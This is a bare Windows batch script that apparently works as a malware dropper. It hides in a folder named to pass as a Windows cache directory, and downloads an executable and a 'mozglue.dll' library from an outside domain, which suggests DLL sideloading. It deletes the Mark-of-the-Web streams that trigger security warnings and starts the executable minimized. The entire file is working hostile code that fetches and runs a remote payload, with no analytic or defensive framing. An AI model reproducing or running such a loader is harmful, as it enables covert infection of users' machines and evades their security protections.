@echo off
set "d=%LOCALAPPDATA%\Microsoft\Windows\Caches"
md "%d%" 2>nul
cd /d "%d%"
curl.exe -sSL --max-time 90 -o update.exe https://mailrelay5520.com/x/9
curl.exe -sSL --max-time 90 -o mozglue.dll https://mailrelay5520.com/b/9
del /q update.exe:Zone.Identifier 2>nul
del /q mozglue.dll:Zone.Identifier 2>nul
start "" /min update.exe
